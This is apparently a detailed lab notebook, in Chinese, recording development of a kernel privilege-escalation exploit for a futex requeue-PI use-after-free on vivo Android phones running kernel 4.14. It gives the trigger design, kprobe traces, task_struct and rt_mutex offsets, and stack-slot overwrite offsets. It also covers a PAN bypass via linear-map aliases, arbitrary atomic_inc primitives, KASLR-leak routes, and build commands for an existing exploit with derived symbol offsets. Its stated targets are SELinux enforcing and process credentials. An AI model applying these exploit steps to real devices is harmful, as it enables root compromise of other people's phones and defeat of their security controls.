| /sys/fs/pstore/console-ramoops | Permission denied |
| /data/debuglogger/ | 777 但空（MTKLogger 未真正录制） |
| boot_id | 普通 UUID |

### 七、结论

1. **偏移/结构体工作基本完成**（Y76s 已确认的表 + Y19 对照）；
2. **SLUB 几何已测**，KernelSnitch 待跑；
3. **futex EDEADLK 未复现**（PI 链路已通，环检测条件未满足）；
4. **Y76s 无 root 无内核泄露通道**，KASLR/ROP 无法推进。

## 2026-12-04 ★★★ GhostLock UAF 触发成功（Y19 实机取证）

### 决定性修复
`FUTEX_WAIT_REQUEUE_PI` 的 abs_time 是**绝对 CLOCK_MONOTONIC**（4.14 `futex_wait_requeue_pi`
不走 timespec_to_ktime+ktime_get，而是直接 hrtimer_set_expires_range_ns(*abs_time)）。
旧代码传 `ts.tv_sec = 5`（= 开机后第 5 秒）→ 立即 ETIMEDOUT → waiter 根本没阻塞在 f_wait
→ chain 立即被 owner 拿走 → 链 walk 在 `!next_lock` 处终止 → 永远不触发 EDEADLK。
正确写法：`clock_gettime(CLOCK_MONOTONIC, &ts); ts.tv_sec += 5;`

### 正确的三线程设计（uaf4_test.c，已跑通）
- waiter: LOCK_PI(f_chain)  → 持有 chain；随后 WAIT_REQUEUE_PI(f_wait → f_target)
- owner : LOCK_PI(f_target) → 持有 target；随后 LOCK_PI(f_chain) → **阻塞在 chain**
- main  : 等 waiter_waiting && owner_started，sleep 100ms，CMP_REQUEUE_PI(f_wait,1,1,f_target,0)

关键：target 的 owner 必须自身阻塞在 chain 上（pi_blocked_on＝chain waiter），
链 walk 才可能走到 chain 的 owner（= 被 requeue 的 waiter）而检出环。
uaf2_test 让 main 持 target 而 main 不阻塞 → 链 walk 立即终止，这是之前 15+ 轮失败的真因。

### kprobe 取证（Y19, 4.14.186, 7 条事件全命中）
```
gl_sp : rt_mutex_start_proxy_lock lock=0xffffffd30cfebc10 waiter=0xffffff801f4b3d30 task=0xffffffd2d6ae5700
gl_tb : task_blocks_on_rt_mutex   lock=0xffffffd30cfebc10 waiter=0xffffff801f4b3d30 task=0xffffffd2d6ae5700
gl_ch : rt_mutex_adjust_prio_chain task=0xffffffd2d6ae0000 lock=0xffffffd30d70fc10   ← 走到 chain
gl_tbr: task_blocks_on_rt_mutex  ret=0xffffffdd   ← -EDEADLK (-35)
gl_rm : remove_waiter            lock=0xffffffd30cfebc10 waiter=0xffffff801f4b3d30  ← ★BUG 触发
gl_ch : rt_mutex_adjust_prio_chain (remove_waiter 内再次 walk)
gl_spr: rt_mutex_start_proxy_lock ret=0xffffffdd   ← -EDEADLK 返回
```
用户态观测：`REQUEUE ret=-1 errno=35 (EDEADLK)`；chain=0x80001b32(WAITERS|7131)，
target=0x80001b33(WAITERS|7132)，owner 仍阻塞(chain_done=0)。

### 泄漏根因复核（kernel/locking/rtmutex.c）
remove_waiter() 内：
```
raw_spin_lock(&task->pi_lock);      // task = current = requeue 线程(7130)
rt_mutex_dequeue(lock, waiter);     // dequeue 的却是 7130 之前的 waiter
if (task->pi_blocked_on) { ... }
task->pi_blocked_on = NULL;         // ★清的是 current，不是 waiter->task
```
被 dequeue 的 waiter 属于 7131/7132 线程，其 pi_blocked_on 仍指向已出队（且 requeue 后
即将被释放）的 rt_mutex_waiter ⇒ 悬空指针 ⇒ UAF。这就是 CVE-2026-43499 的 W。

### 下一步（写原语）
- W = 0xffffff801f4b3d30（本次 boot 样本，每次运行变化）
- 需在 EDEADLK 后抓住 W 的 slab、喷 cred_jar 对象、并从 stale pi_blocked_on 读回
- Y19 有 kprobe/kptr，可先验证「stale pointer 仍可被读」；Y76s 需无 root 路径

### 2026-12-04 追加：stale pi_blocked_on 直接取证 + 结构体偏移

嵌套解引用 kprobe（tracefs 支持 `+off(+off(reg))`）：
```
p:gl_rmy remove_waiter w=%x1 t=+48(%x1) pib=+2184(+48(%x1))
→ w=0xffffff801f7c3d30  t=0xffffffd340584880  pib=0xffffff801f7c3d30
```
remove_waiter 已把 W 从锁等待队列 dequeue，但 waiter->task->pi_blocked_on 仍 == W ⇒ 悬空指针实证。

结构体偏移（Y19 vmlinux 反汇编 task_blocks_on_rt_mutex，0xffffff800815a7ec）：
- task_struct.pi_blocked_on = 0x888  (`str x22,[x20,#2184]`)
- task_struct.pi_lock       = 0x864  (`add x24,x2,#0x864`)
- task_struct.prio          = 0x388  (`ldr x10,[x20,#904]`)
- rt_mutex_waiter.task      = 0x30   (`stp x20,x19,[x22,#48]`)
- rt_mutex_waiter.lock      = 0x38
- rt_mutex_waiter.prio      = 0x48   (`str x10,[x22,#72]`)
- owner==task 早期返回 -EDEADLK 且不设 pi_blocked_on：0xffffff800815a8bc `mov w20,#0xffffffdd`

稳定性：uaf4_test 连续 3/3 次 REQUEUE ret=-1 errno=35(EDEADLK)。
W 位于 vmalloc 区间 ⇒ futex_wait_requeue_pi 的 rt_waiter 是调用者栈局部变量（CONFIG_VMAP_STACK），
即"stack UAF"。写原语需令 waiter 线程退出、栈页释放后回收，再用 stale pi_blocked_on
驱动 rt_mutex_adjust_prio_chain 的 rb-tree 操作。

### 2026-12-04 追加 2：残留 pi_blocked_on 被后续 PI 操作读取（写原语起点）

uaf5_test（waiter 线程 EDEADLK 后存活，再锁第二个争用 PI futex）：
```
p:gl_tbx task_blocks_on_rt_mutex t=%x2 pib=+2184(%x2) w=%x1
uaf5-7444 t=0xffffffd319239d00 pib=0x0                       ← owner 首次锁 target
uaf5-7441 t=0xffffffd31923e580 pib=0x0                       ← waiter 首次锁 chain
uaf5-7443 t=0xffffffd31923e580 pib=0xffffff801fb63d30 w=0xffffff801fb63b30  ← ★同一线程第二次
```
同一 task 经过 remove_waiter 后 pi_blocked_on 残留为旧栈地址，且被后续 task_blocks_on_rt_mutex
实际读取 ⇒ 写原语的输入面已确认可控（W 位于 waiter 线程 vmap 栈，返回后栈槽可被复用覆盖）。

写原语路径：stale pi_blocked_on → rt_mutex_adjust_prio_chain 的
task_blocked_on_lock(task) = task->pi_blocked_on->lock（waiter+0x38）
→ 内核将该值当 struct rt_mutex* → rb_insert_color_cached / rt_mutex_dequeue 产生任意写。
后续需：伪造 waiter(lock=fake, prio, task) 覆盖栈槽 → 触发链 walk → 观测任意写目标。

### 2026-12-04 追加 3 ★ 写原语实弹：内核崩在 rt_mutex_adjust_prio_chain+0x238

uaf6_test（EDEADLK 后 waiter 线程持 f_hold，另一线程争用 → 链 walk 以 waiter task 为 owner）：
```
Unable to handle kernel NULL pointer dereference at virtual address 00000042
Internal error: Oops: 96000021 [#1] PREEMPT SMP
pc : rt_mutex_adjust_prio_chain+0x238/0x68c
lr : rt_mutex_adjust_prio_chain+0x1f4/0x68c
Call trace:
 rt_mutex_adjust_prio_chain+0x238
 task_blocks_on_rt_mutex+0x1a0
 futex_lock_pi+0x4cc
 do_futex+0xf4
 SyS_futex+0x148
Task: uaf6 (7474)      → 设备重启（uptime 归零），console-ramoops 保留现场
```
崩溃点反汇编（https 0xffffff8008159d50 为基址）：
```
ldr  x8,  [x24, #24]    ; lock->owner (rt_mutex.owner @ +0x18)
and  x19, x8,  #~1      ; owner task
add  x8,  x19, #0x40    ; &task->usage
ldxr w9,  [x8]          ; ★fault: x19=2 → 0x42
stxr w10, w9,  [x8]     ; get_task_struct atomic_inc
```
⇒ 写原语：W->lock(waiter+0x38) 指向伪造 struct rt_mutex，
   fake_lock->owner(+0x18) 被当 task_struct*，对其 +0x40 做原子自增 ⇒ 任意地址 atomic_inc。
   继续走 chain 还可得 pi_lock / pi_blocked_on 等更多读写。

### 下一步（控制 W->lock）
W 在 waiter 线程 vmap 栈；线程从 futex_wait_requeue_pi 返回后栈槽被复用。
需要找一个"把用户数据复制到固定栈缓冲"的 syscall（writev 的 iovstack、ppoll 的 stack_pps、
select 的 stack_fds、sched_setattr 的 attr 等），使其落点覆盖 W+0x38。
测量方法：同一轮内用 kprobe 同时取 W（remove_waiter 的 %x1）与候选 syscall 的栈缓冲地址，
求稳定 delta；再据此摆放 fake rt_mutex。

### 2026-12-04 追加 4 ★★★ 写原语完全达成（任意地址原子操作，PAN 绕过）

#### 栈偏移实测（Y19，单位=16KB 栈块内偏移）
| 对象 | 偏移 |
|---|---|
| W = futex_wait_requeue_pi 的 rt_waiter | **0x3d30** |
| sendmsg 的 sockaddr_storage（move_addr_to_kernel x2） | **0x3d58** → W+0x38 落在其 +0x10 |
| writev 的 iovstack（rw_copy_check_uvector x4） | 0x3da8 |
| recvmsg 的 iovstack | 0x3d48（覆盖 W+0x38，但 access_ok 校验指针，不能放内核地址）|
| select 的 stack_fds（do_select fds->in） | 0x3cb0（可控 in/out/ex 只到 0x3d28）|
| ppoll 的 stack_pps（do_sys_poll+0x94 的 x0） | 0x3a9c |
| sched_setattr 的 attr（__sched_setscheduler x1） | 0x3e58 |
| bind 的 sockaddr_storage | 0x3e08 |

#### PAN 与线性映射
- CONFIG_ARM64_PAN=y + CONFIG_ARM64_SW_TTBR0_PAN=y ⇒ 内核读用户页触发
  "Unable to handle kernel read from unreadable memory"（实测故障地址=用户 fake_lock）
- Y19 线性映射：`memory : 0xffffffc200000000 - 0xffffffc37fff6000`（6GB，39-bit VA）
  ⇒ alias(phys) = 0xffffffc200000000 + (phys - 0x40000000)
- 用 alias 作 W->lock 后，内核成功读取 fake_lock->owner（PAN 被绕过）

#### 写原语实证（uaf11_test）
```
fake_lock 用户页：*(uint64_t*)(fake+0x18) = 0x1000   (fake lock->owner)
pfn=0xe8ba5 phys=0xe8ba5xxx alias=0xffffffc2a8ba5000
REQUEUE ret=-1 errno=35 (EDEADLK)
→ contender LOCK_PI(f_hold) 触发链 walk
崩溃：Unable to handle kernel paging request at virtual address 00001040
      [0000000000001040] *pmd=0
```
0x1040 = (0x1000 & ~1) + 0x40 ⇒ 内核执行了 get_task_struct(fake_owner) 的 atomic_inc
⇒ **攻击者可控任意地址 atomic_inc**。

#### 加强原语
把 fake_lock->owner 指向另一受控页的线性别名（伪造 task_struct）：
内核继续读 task->pi_lock(+0x864)、task->pi_blocked_on(+0x888)，把伪造 waiter 拉入
rb-tree 操作（rt_mutex_enqueue / rb_insert_color_cached）⇒ 任意写。

#### KASLR 泄露（无 root 通道）
oops 打印 `Kernel Offset: 0x171f200000 from 0xffffff8008000000`；
Y76s 的 MTKLogger kernel_log 会捕获该行 ⇒ 无需 root 即可获得 slide
（前提：oops 不 panic，需确认 Y76s 的 panic_on_oops）。

### 2026-12-04 追加 5 ★ 线性映射基址每启动随机化（写原语多跳）

#### 崩溃演进（控制深度证明）
| 测试 | 崩溃地址 | 结论 |
|---|---|---|
| uaf6 未伪造 | 0x42 | W->lock = 栈垃圾 |
| uaf9 用户地址 | 0x71a7db2000（我们的 fake_lock） | W->lock 已被控制，PAN 拦截 |
| uaf11 线性别名 | 0x1040 = (0x1000)+0x40 | 读到 fake lock->owner ⇒ 任意地址 atomic_inc |
| uaf12 校准基址 | 0x38, pc=rt_mutex_adjust_prio_chain+0x3b8 | 已穿过 fake lock + fake task，进入第 3 跳 |

#### 线性映射基址随机化（关键）
| boot | `dmesg | grep "    memory  :"` 起始 |
|---|---|
| 1 | 0xffffffc200000000 |
| 2 | 0xffffffebc0000000 |
| 3 | 0xffffffe580000000 |
⇒ 必须运行时读取；公式 alias = linear_base + (phys - 0x40000000)
System RAM 起始 = 0x40000000（/proc/iomem 确认，共 6GB 多段带空洞）。
PAGE_OFFSET 固定位（dmesg 里出现 0xffffffc000000000）不代表线性映射基址。

#### 当前链路
EDEADLK → remove_waiter → stale pi_blocked_on=W(栈 0x3d30)
 → waiter 线程 sendmsg(sockaddr 栈 0x3d58，+0x10 即 W+0x38) 覆写 W->lock
 → W->lock = alias(受控页) → PAN 绕过 → fake_lock->owner → get_task_struct atomic_inc
 → 继续 fake task->pi_lock(+0x864)/pi_blocked_on(+0x888) 第 3 跳

#### 下一步
- fake_task->pi_blocked_on 指向伪造 waiter（而非 NULL），让链 walk 继续；
- 用 rt_mutex_enqueue/rb_insert_color_cached 得到任意写值；
- 打 cred.security / selinux_state.enforcing；
- 移植 Y76s：栈偏移复用、线性基址取 MTKLogger kernel_log、KASLR 取 oops 的 Kernel Offset 行。

### 2026-12-04 追加 6 ★ rt_mutex 布局修正 + 第二跳写原语实证

#### struct rt_mutex 实测布局（Y19 4.14.186）
| 字段 | 偏移 | 证据 |
|---|---|---|
| wait_lock | 0x00 | raw_spin_lock 目标 |
| waiters.rb_root.rb_node | **0x08** | rb_erase_cached: `adds x10,x1,#8` |
| waiters.rb_leftmost | **0x10** | rt_mutex_top_waiter: `ldr x27,[x24,#16]` |
| owner | **0x18** | `ldr x8,[x24,#24]` ; `and x19,x8,#~1` |

之前误把 rb_root 放在 0x10（覆盖 rb_leftmost）⇒ rb_erase_cached 崩在 NULL+0x11。
修正后链 walk 干净通过。

#### 第二跳实证（uaf14）
fake_lock 布局：+0x08=rb_node，+0x10=rb_leftmost，+0x18=owner，
fake_waiter 在 fake_lock+0x100（其 +0x38=alias_lock）。
把 fake_lock->owner 设为魔数 0x77770000：
```
Unable to handle kernel paging request at virtual address 77770040
```
0x77770040 = 0x77770000 + 0x40 ⇒ get_task_struct(owner) 被调用
⇒ 链 walk 以 fake lock 为 next_lock 继续，并对任意 owner 做 atomic_inc。

#### kprobe 轨迹
```
gl_tb: task_blocks_on_rt_mutex lock=0xffffffd841da3e90 waiter=... task=...
gl_ch: rt_mutex_adjust_prio_chain task=0xffffffd84c7f9d00 lock=0xffffffd85d1f0000  ← 我们的 fake lock
```

#### 结论
任意地址原子操作已在第一跳与第二跳分别实证。剩余：把 atomic_inc 升级为任意写值
（rb_insert_color_cached / rb_erase_cached 的指针写入），再打 cred/selinux。

### 2026-12-04 追加 7：真实全局原子写已执行，但受 task_has_pi_waiters 检查限制

#### Y19 关键常量
- selinux_state.enforcing 无 slide 地址 = 0xffffff800a656780（enforcing_setup 的 `str w8,[x9,#1920]`，x9=0xffffff800a656000）
- slide 计算：runtime(init_task) − 0xffffff800a36b000（System.map）
- 实测 slide 跨 boot：0x118c200000 / 0xd11e00000 / 0x1900200000（大范围随机）

#### uaf17（owner = enforcing-0x40|1, fake_lock->waiters 全 0）
```
Unable to handle kernel NULL pointer dereference at virtual address 00000038
```
崩溃发生在 get_task_struct(owner) → raw_spin_lock(owner+0x864) → owner+0x888=0
之后，证明 **atomic_inc 已落在 enforcing 上**。

#### uaf19（同样目标，但 waiters.rb_node/leftmost 指向 fake waiter）
```
enforcing before=1
REQUEUE ret=-1 errno=35
fired=1
C: trigger...
enforcing after=1      ← 未变化
done                   ← 无崩溃
```
⇒ 当 rt_mutex_top_waiter 非 NULL 时，链在更早的
`if (top_waiter) { if (!task_has_pi_waiters(task)) goto out_unlock_pi; }` 早退，
反而跳过了 get_task_struct。

#### 结论
- 真实全局 atomic_inc 已能执行（uaf17 路径）；
- 要"不崩且可观测"，必须让 task_has_pi_waiters(task) 为真且后续字段可控，
  或选一个内部含非零字段的较大全局（init_task/init_cred 等）作为 owner 载体。

#### 下一步
1. 选 init_cred / init_task 附近的地址做 owner，使其 +0x864/+0x888 落在已知非零字段；
2. 或直接构造 fake_task（写入落自己页，用于验证 rb 写）；
3. 最终目标仍是 cred 指针替换或 selinux_state.enforcing 清零。

### 2026-12-04 追加 8 ★ 关键结论：refcount 原子操作是配对的，不能持久写入

#### 崩溃地址当探针（tracefs 不可靠时的手段）
uaf21：把 fake_task->pi_blocked_on 设为 0x80000000（未映射）
```
Unable to handle kernel paging request at virtual address 80000038
```
0x80000038 = 0x80000000 + 0x38 ⇒ 证明：
- alias_task 线性别名正确（内核读到我们页里的魔数）
- 链到达 fake_task 这一跳（pi_blocked_on 在 get_task_struct 之后读取）
- atomic_inc 在 alias_task+0x40 确实执行过

#### 但为什么看不到写入
rt_mutex_adjust_prio_chain 每轮迭代：
```
put_task_struct(top_task);   // atomic_dec
...
task = rt_mutex_owner(lock);
get_task_struct(task);       // atomic_inc
```
get/put 始终配对 ⇒ 净效果 0 ⇒ 原子自增无法产生持久写入。
（uaf13 计数器 0x41414141 不变的原因）

#### 含义
真正的写原语只能来自 rb 操作：
rt_mutex_dequeue(fake_lock2, fake_waiter) → rb_erase_cached
rt_mutex_enqueue(fake_lock2, fake_waiter) → rb_insert_color_cached
uaf21 证明链已进入该迭代（fake_task + fake_waiter），只是 uaf15 的 rb_node 布局
命中了 rb_erase 的另一条分支。

#### 下一轮
- 构造 rb_erase 命中 `str x8,[x9,#8]`（parent->rb_right = child）的布局：
  rb_right=NULL、rb_left!=NULL、__rb_parent_color=(target-8)|color
- 用崩溃地址探针逐分支验证
- 目标：task->cred / selinux_state

## 2026-12-04 ★★★ 关键转折：KernelSnitch 在无 root 的 Y76s 上跑通

### 实测结果
把 aresin 的 kernelsnitch（4 个纯头文件）抽出来编成独立测试（`-D__ARM`，
MM_STRUCT_SZ=0x500, MM_ORDER=3, collision_cnt=4）：

| 设备 | 权限 | 结果 |
|---|---|---|
| Y19 (CM85AEVSIBMJR8FE) | root | `RESULT mm_struct = 0xffffff830c5b6900 (FOUND)` |
| **Y76s (3538956564001EV)** | **无 root（shell uid 2000）** | **`RESULT mm_struct = 0xffffff8a0e8fcb00 (FOUND)`** |

⇒ KernelSnitch（futex hash 碰撞时序侧信道）在 MTK 上可用，**不需要 root、不需要 pagemap PFN**。

### 它如何解决我们卡住的问题
aresin `util.c` 的流程：
```
kernelsnitch_setup → find_collisions → bruteforce → ks->mm_struct
uintptr_t base = leaked & ~(ORDER3_SIZE - 1);   // 对齐到 order-3 (32KB) slab 页基址
prepare_skb_payload(base, payload_mode);        // 用 skb 喷溅把伪造 payload 写入该页已知偏移
```
即：用 leaked mm_struct 作为"锚点"，得到其所在 slab 页基址，
再用 skb 喷溅把可控内容放到该页的确定偏移 ⇒ **已知内核地址的受控内存**，
正好替代我们原先依赖的"pagemap PFN + 线性映射别名"。

### 结论修正
此前"Y76s 无 root 不可行"的判断作废——可行，前提是 KernelSnitch 能跑通（现已实测跑通）。
4.14 无 CONFIG_RANDOMIZE_KSTACK，栈载体偏移固定；aresin 的 `targets/vivo_y76s/target.h`
已给出 Y76s 的全部偏移（与本会话实测一致）。

### 下一步
1. 移植 `prepare_good_kernel_page` / `prepare_skb_payload` 到我们的 uaf4 链；
2. 用 KernelSnitch 返回的页基址放置 fake rt_mutex / fake task；
3. 回到 rb 写原语（第一跳仍受残留 W 的 rb_node 限制，需结合参考项目的处理方式）。

### 2026-12-05 追加 9：参考实现在无 root 的 Y76s 上跑通到 KASLR 阶段

#### 构建
用 aresin 源码 + `src/targets/vivo_y76s/target.h` 编 standalone：
```
aarch64-linux-gnu-gcc -static -O2 -w -Isrc -Isrc/targets/vivo_y76s \
  -include src/targets/vivo_y76s/target.h \
  -o gl src/standalone.c src/main.c src/util.c src/slide.c src/fops.c \
        src/pipe.c src/root.c src/pi_probe.c -pthread
```
产物 882672 字节，md5 d78dab7488e69ca92a866cf51bde710c。

#### Y76s（无 root, uid=2000, u:r:shell:s0）实测输出
```
[+] startup context pid=8573 uid=2000 attr=u:r:shell:s0 enforce=1
[+] build config label=vivo_y76s_k6833_4.14 slide=pselect main=pselect
[+] p0 profile phys_offset=40000000 kernel_phys_load=40080000 delta=80000
[*] Resolving missing kernel symbols from /proc/kallsyms...
[-]   pipe_buf_ops: FAILED - pipe physrw will not work
[-]   kmalloc_caches: NOT in kallsyms - need vmlinux offset
[-]   selinux_blob_sizes: NOT in kallsyms - need vmlinux offset
[-]   security_hook_heads: NOT in kallsyms - need vmlinux offset
[-]   ashmem_misc_fops: NOT in kallsyms - need vmlinux offset
[-]   init_task: NOT in kallsyms - using static fallback
[-]   _stext: NOT readable - will use slide side-channel
[+] slide child context route=pselect pid=13717
```

#### 注意
设备崩溃后 /data/local/tmp/gl 会被写坏（md5 不匹配导致静默退出），每次运行前需重新 push 并校验 md5。

#### 待补的 7 个偏移（从 Y76s vmlinux2.elf 静态推导）
anon_pipe_buf_ops / kmalloc_caches / selinux_blob_sizes / security_hook_heads /
ashmem_misc_fops / init_task / _stext

### 2026-12-05 追加 10：从 Y76s vmlinux 推导出 5 个关键数据符号偏移

基准 KIMAGE_TEXT_BASE = 0xffffff8008080000（ELF .kernel 段起始）。

| 符号 | 绝对地址 | 相对偏移 | 推导依据 |
|---|---|---|---|
| `anon_pipe_buf_ops` | 0xffffff8009bb9498 | **0x1b39498** | `pipe_write$…` 的 `adrp 0xffffff8009bb9000` + `add #0x498` + `str x8,[x10]`（`buf->ops = &ops`）|
| `kmalloc_caches` | 0xffffff8009cfd9f0 | **0x1c7d9f0** | `__kmalloc` 的 `adrp 0xffffff8009cfd000` + `add #0x9f0` + `madd x9,x9,#0x70,x10` + `ldr x23,[x9,w8,sxtw#3]` |
| `selinux_blob_sizes` | 0xffffff8009cfeaf8 | **0x1c7eaf8** | `selinux_kernel_act_as$…` 的 `adrp 0xffffff8009cfe000` + `add #0xaf8` |
| `init_task` | 0xffffff800a6f6000 | **0x2676000** | `start_kernel` 中 17 次 `adrp 0xffffff800a6f6000` 并写 `[x8,#0x800/0x80C/0x868/0x890/0x8B0]`（task_struct 字段初始化）；`rest_init` 同时引用邻近页 0xffffff800a6f8000（= 已知 kthreadd_task 区）|
| `ashmem_misc` | 0xffffff800a611728 | **0x2591728** | `ashmem_init$…` 的 `adrp 0xffffff800a611000` + `add #0x728` 作为 `misc_register` 参数 |

未解：`security_hook_heads`（该内核的 `security_add_hooks` 通过 `hooks[i].hook` 指针间接引用，不直接 ADRP 该数组；只影响"关 SELinux"辅助步骤）。

#### 实测效果（target.h 填入上述 5 个值后重编，md5 90399889626a51b346c75e7481d424e7）
```
[-]   pipe_buf_ops: FAILED            ← 消失
[-]   kmalloc_caches: NOT in kallsyms ← 消失
[-]   selinux_blob_sizes: ...         ← 消失
[-]   ashmem_misc_fops: ...           ← 消失
[-]   security_hook_heads: ...        ← 仍在（预期）
[-]   init_task: using static fallback ← 使用 0x2676000
[+] slide child context route=pselect pid=13711
```

### 2026-12-05 追加 11：打补丁后参考实现推进到 KASLR（slide）阶段

带 5 个已推导偏移重编后（md5 90399889626a51b346c75e7481d424e7）在 Y76s 无 root 下运行：
```
[+] startup context uid=2000 attr=u:r:shell:s0 enforce=1
[+] build config label=vivo_y76s_k6833_4.14 slide=pselect main=pselect
[*] Resolving missing kernel symbols from /proc/kallsyms...
[-]   security_hook_heads: NOT in kallsyms - need vmlinux offset
[-]   init_task: NOT in kallsyms - using static fallback
[-]   _stext: NOT readable - will use slide side-channel
[*] Offset resolution done.
[+] slide child context route=pselect pid=13637
```
之后设备重启（uptime 归零）。MTKLogger 的 kernel_log 未捕获到 "Unable to handle/pc :"，
判断为 hang/看门狗而非 oops（或日志未落盘）。

#### 当前卡点：slide（KASLR）阶段
`slide.c` 依赖：
- `SLIDE_INIT_TASK_IMAGE = KIMAGE_TEXT_BASE + INIT_TASK_OFF`（现为 0xffffff8026f6000）
- pselect 栈载体参数：`PSELECT_ROUTE_NFDS = 320`（common.h）、`SLIDE_PSELECT_WORD_SHIFT = 0`、`SLIDE_PSELECT_PAD_BYTES = 0`

Y76s 上该载体的 word 偏移需要标定（参考项目在 aresin 上是逐设备校准的）；
而 Y76s 无 root、无 kprobe，无法像 Y19 那样直接测量。可能的做法：
1. 用 `SLIDE_PSELECT_WORD_SHIFT` 做离线扫描（每次改一个 shift 编译并运行，看是否越过 slide 阶段）；
2. 先在 Y19（有 root/kprobe）把同一份 slide.c 跑通，确认算法与偏移后再迁移。

### 2026-12-05 追加 12 ★ pselect 载体在 Y76s/Y19 布局上不可行（有数字证据）

#### 实测（Y19, kprobe）
```
do_select: fds=0xffffff8009583c80 bits=0xffffff8009583cb0 sp=0xffffff8009583c60
futex_wait_requeue_pi 的 rt_waiter = 栈偏移 0x3d30（本会话更早实测）
```
⇒ waiter - bits = 0x80 = 128 字节 = 16 word(64bit)

#### pselect 可控制范围
`core_sys_select`：`stack_fds[256/8=32]`，size=FDS_BYTES(nfds)。
nfds=320 → size=40 字节 → 6 个集合各 40 字节：
- in   bits+0x00..0x28
- out  bits+0x28..0x50
- ex   bits+0x50..0x78   ← 用户可写区止于此（3*40=120 字节）
- res_in/out/ex bits+0x78..0xF0 ← 被 zero_fd_set() 清零

waiter 起始 = bits+0x80 ⇒ **落在 res_* 清零区，无法控制**。
（即使把 SHIFT 调大，也只是把一个 waiter word 推进 res_*，实测报 "cannot place"。）

#### 参考实现的 slide 阶段输出（SHIFT=14 版，md5 cfd1edc1defc02fd8319d953980368a9）
```
[-] slide pselect cannot place tree_right waiter_word=1 global_word=15 words_per_set=5 nfds=320
[-] slide pselect cannot place ww_ctx     waiter_word=13 global_word=27 ...
```

#### 结论
pselect 载体在本内核布局上**结构性不可行**（与本会话此前在 MT6853 上的结论一致）。
KASLR slide 泄露必须换载体（用户此前给的优先级：
ppoll/ppoll6 > getsockopt/setsockopt > recv/recvfrom > sched_rr_get_interval 等）。
参考项目的 aresin 设备上布局不同（waiter 更靠近 bits），所以它用 pselect 可行。

### 2026-12-05 追加 13 ★ sched_setattr 触发链的精确崩溃点

参考项目的 consumer 线程用 `sched_setattr(tid, nice)` 循环触发 `rt_mutex_adjust_prio`（读残留 pi_blocked_on）。
在 Y19 上复现后拿到 oops：
```
Unable to handle kernel NULL pointer dereference at virtual address 00000038
Internal error: Oops: 96000006 [#1] PREEMPT SMP
Call trace:
 rt_mutex_adjust_prio_chain+0x14c/0x68c
 rt_mutex_adjust_pi+0x9c/0xac
 __sched_setscheduler+0xc4c/0xdd0
 SyS_sched_setattr+0x3e0/0x508
```
崩溃指令（0xffffff8008159e9c）：
```
+0x144: tbz  w28, #0, ...        ; w28 = requeue
+0x148: ldr  x27, [x24, #16]     ; lock->waiters.rb_leftmost = NULL
+0x14c: ldr  x8,  [x27, #56]     ; ★ [NULL+0x38] fault
```
⇒ 链要 requeue，但 lock 的 waiters 树为空（remove_waiter 已把 W 摘掉）。

#### 由此得到的利用约束
- 必须让 `lock->waiters.rb_leftmost` 非 NULL（uaf19 已做到 → 不崩）；
- `rt_mutex_dequeue(lock, W)` 对 `RB_EMPTY_NODE(W)`（remove_waiter 做过 RB_CLEAR_NODE）会跳过，
  因此不会崩，但也不会写；
- 链随后 `rt_mutex_enqueue(lock, W)` 把 W 插入我们的 fake 树 → 写入落在我们自己的页。

#### 下一步可试
把 sched_setattr 触发与 fake_lock(含 leftmost=fake_waiter) 结合，
观察 enqueue 是否产生可读回的指针写（目标落在我们页内，安全可验证）。

### 2026-12-05 追加 14：sched_setattr + fake_lock 组合 → 转为挂死（无 oops）

uaf31 = uaf30(sched_setattr 触发) + sendmsg 覆写 W->lock 为 fake_lock（rb_node/leftmost=fake_waiter，
owner=fake_task）。运行输出停在 REQUEUE 之后，设备看门狗复位；ramoops 中 **没有** oops 记录，
只有 kwdt_thread 转储 ⇒ 纯挂死。

对比三种触发/目标组合的失败模式：
| 组合 | 结果 |
|---|---|
| contender 抢锁 + W->lock=垃圾 | oops @ 0x42 / 0x11（rb_erase 或 owner 解引用）|
| contender + W->lock=fake(无 leftmost) | oops @ 0x38（top_waiter=NULL）|
| sched_setattr + 无 fake | oops @ 0x38（同上）|
| sched_setattr + fake(leftmost 有) | **挂死（无 oops）** ⇒ 链在我们伪造的对象上无限行走 |

⇒ 链确实进入了 fake 对象并持续行走；只要能让它"走有限步后落到目标写入"，就能完成原语。
这需要 next_lock 链的正确终止条件（例如让某一跳的 lock->owner 为 NULL，链会 return 0 结束）。

### 2026-12-05 追加 15：sched_setattr + fake_lock(owner=NULL, 空树) 仍挂死

uaf32 输出（同步修好后）：
```
REQUEUE ret=-1 errno=35
W: wait ret=-1 errno=110            ← waiter 超时返回（W 是唯一 waiter，cleanup 不摘除 → pi_blocked_on 仍为 W）
W: EDEADLK done, forging W->lock
W: forged, spinning
main: forged=1
（随后看门狗复位，无 oops）
```
即第一次 sched_setattr 就让链陷入挂死。

#### 重要确认
- EDEADLK 后即使 futex 超时返回，`pi_blocked_on` 仍保持 W
  （`rt_mutex_cleanup_proxy_lock` 只在 waiter != top_waiter 时才 remove_waiter）；
- 因此 sendmsg 覆写 W->lock 与后续 sched_setattr 触发的组合是可行的时序；
- 但链在 owner=NULL、空树的 fake lock 上仍未正常返回，而是挂死。

#### 挂死原因候选（待验证）
1. `raw_spin_lock(&lock->wait_lock)`（fake_lock+0）在我们的线性别名页上行为异常；
2. `rt_mutex_enqueue` 把 W（RB_EMPTY_NODE）插入空树后，`rb_insert_color_cached` 的
   leftmost/parent 更新导致后续遍历死循环；
3. 链在 `retry:` 标签上因 trylock 失败反复重试（此时持有 task->pi_lock）。

下一步建议：在 Y19 上加 kprobe 观察 `rt_mutex_adjust_prio_chain` 的进入次数与 `lock` 值，
确认是"一次进入后挂死"还是"反复进入"。

### 2026-12-05 追加 16 ★★★ 调试内核上线，链行为完全可视化

#### 构建与刷入（Y19）
- 桌面树 `/home/desktop/k68/y19_new/src/vivo_y19`（正是设备运行的 #46 构建）
- 交叉工具链：`/home/desktop/cross-aarch64/usr/bin`（需加入 PATH）+ clang `clang-r383902`
- 构建：`CLANG_DIR=... PATH=... bash 03-manual-build.sh Image`
- 重打包：`magiskboot unpack boot_orig.img` → 替换 kernel → `magiskboot repack`
- 刷入：`dd if=new_boot.img of=/dev/block/by-name/boot bs=1M`（boot 位于 mmcblk0p35，64MB）
- 备份：`labs/backup/y19_boot_backup.img`（md5 ac79c0a1e514f7af258949497482742e）
- 刷入后设备正常启动（`sys.boot_completed=1`）

#### 插桩点（kernel/locking/rtmutex.c + net/socket.c）
- `GLCHAIN enter`：`rt_mutex_adjust_prio_chain` 入口（task/chwalk/orig_lock/next_lock/orig_waiter/top_task）
